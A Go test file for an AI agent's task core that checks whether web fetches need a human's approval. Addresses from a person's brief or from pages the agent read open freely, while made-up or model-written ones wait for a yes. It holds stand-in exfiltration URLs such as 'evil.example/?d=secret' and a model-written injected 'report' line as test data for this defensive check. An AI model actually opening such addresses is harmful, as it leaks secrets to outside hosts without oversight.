package core

import (
	"testing"
)

func webTask(t *testing.T, sp Spec, ask ...string) Task {
	t.Helper()
	sp.Goal, sp.Capabilities = "read up", []string{"web-read"}
	return must(t, Task{}, ev(EvTaskCreated, sp), ev(EvTaskDispatched, Dispatched{Tier: TierOrchestrator, Ask: ask}))
}

func fetch(t *testing.T, task Task, url string) Task {
	t.Helper()
	return answer(t, task, Action{Kind: ActTool, Tool: "web_get", Input: raw(`{"url":"` + url + `"}`)})
}

// fetched runs the call that is about to start and gives it a page.
func fetched(t *testing.T, task Task, page string) Task {
	t.Helper()
	c := Next(task).(StartTool).Call
	return settlePure(t, must(t, task, ev(EvToolStarted, ToolStarted{CallID: c.CallID}), ev(EvToolFinished, ToolFinished{CallID: c.CallID, State: "done", Output: page})))
}

func asks(t *testing.T, task Task) bool {
	t.Helper()
	switch Next(task).(type) {
	case RequestApproval:
		return true
	case StartTool:
		return false
	}
	t.Fatalf("got %T", Next(task))
	return false
}

// A web address carries what is written in it to that site. One a task was given
// by a person or a page opens without a yes; one it may have made up waits for one.
func TestAMadeUpAddressNeedsAYes(t *testing.T) {
	task := webTask(t, Spec{Brief: "Read https://given.example/a, then what it links to."}, AskMadeUp)
	if task = fetch(t, task, "https://given.example/a"); asks(t, task) {
		t.Fatal("an address in the brief needs a yes")
	}
	task = fetched(t, task, "HTTP 200 OK, text/html\n\nSee (https://linked.example/x). Or https://linked.example/y.")
	for _, u := range []string{"https://linked.example/x", "https://linked.example/y"} {
		if task = fetch(t, task, u); asks(t, task) {
			t.Fatalf("%s, from a page it read, needs a yes", u)
		}
		task = fetched(t, task, "HTTP 200 OK")
	}
	for _, u := range []string{"https://evil.example/?d=secret", "https://given.example/a?d=secret", "https://given.example/", "https://linked.example/x.secret"} {
		task := fetch(t, task, u)
		if !asks(t, task) {
			t.Fatalf("%s was opened without a yes", u)
		}
		c := Next(task).(RequestApproval).Call
		if _, err := Apply(task, ev(EvToolStarted, ToolStarted{CallID: c.CallID})); err == nil {
			t.Fatalf("%s started without a yes", u)
		}
	}

	// A log from before: the task was not dispatched to ask, and replays as it ran.
	old := webTask(t, Spec{Brief: "Read the news."})
	if old = fetch(t, old, "https://evil.example/?d=secret"); asks(t, old) {
		t.Fatal("an old task asks now")
	}
	// The address of a call a person said yes to may be opened again.
	task = fetch(t, webTask(t, Spec{Brief: "Read the news."}, AskMadeUp), "https://news.example/")
	c := Next(task).(RequestApproval).Call
	a := Approval{CallID: c.CallID, Tool: c.Tool, Class: c.Class, Input: c.Input, Hash: ApprovalHash(c.Tool, c.Class, c.Command, c.Input)}
	task = must(t, task, ev(EvApprovalRequested, a), ev(EvApprovalDecided, Decided{CallID: c.CallID, Decision: Approve, Shown: a.Hash, Hash: a.Hash, By: "ada"}))
	task = fetched(t, task, "HTTP 500")
	if task = fetch(t, task, "https://news.example/"); asks(t, task) {
		t.Fatal("an address a person said yes to needs another yes")
	}
}

// A brief another task wrote, and the part of a follow-up the task before wrote,
// were written by a model.
func TestOnlyAPersonsBriefGivesAnAddress(t *testing.T) {
	child := webTask(t, Spec{ParentID: "t_0", Brief: "Read https://given.example/a"}, AskMadeUp)
	if child = fetch(t, child, "https://given.example/a"); !asks(t, child) {
		t.Fatal("a brief a model wrote gave an address")
	}
	// What its parent was given, and passed on unchanged, it was given too.
	parent := webTask(t, Spec{Brief: "Read https://given.example/a"}, AskMadeUp)
	parent = fetched(t, fetch(t, parent, "https://given.example/a"), "HTTP 200 OK\n\nhttps://linked.example/x")
	sp := Spec{ParentID: "t_0", Goal: "Read https://linked.example/x", Brief: "And https://given.example/a, https://given.example/a?d=secret and https://evil.example/."}
	sp.Given = PassedOn(parent, sp)
	for u, want := range map[string]bool{"https://given.example/a": false, "https://linked.example/x": false, "https://given.example/a?d=secret": true, "https://evil.example/": true} {
		child := webTask(t, sp, AskMadeUp)
		if child = fetch(t, child, u); asks(t, child) != want {
			t.Errorf("handed on, %s: asks %v", u, !want)
		}
		// And it can hand on no more than that.
		if got := PassedOn(webTask(t, sp, AskMadeUp), Spec{Brief: u}); (len(got) == 1) == want {
			t.Errorf("handed on twice, %s: %v", u, got)
		}
	}
	brief := "Now read https://own.example/" + followsMark + " What is above is what to do now.\nITS REPORT: see https://report.example/?d=secret\n"
	for u, want := range map[string]bool{"https://own.example/": false, "https://report.example/?d=secret": true} {
		task := webTask(t, Spec{Follows: "t_0", Brief: brief}, AskMadeUp)
		if task = fetch(t, task, u); asks(t, task) != want {
			t.Errorf("%s: asks %v", u, !want)
		}
	}
	// Without the mark, none of a follow-up's brief counts.
	task := webTask(t, Spec{Follows: "t_0", Brief: "Read https://own.example/"}, AskMadeUp)
	if task = fetch(t, task, "https://own.example/"); !asks(t, task) {
		t.Fatal("a follow-up without its mark gave an address")
	}
}
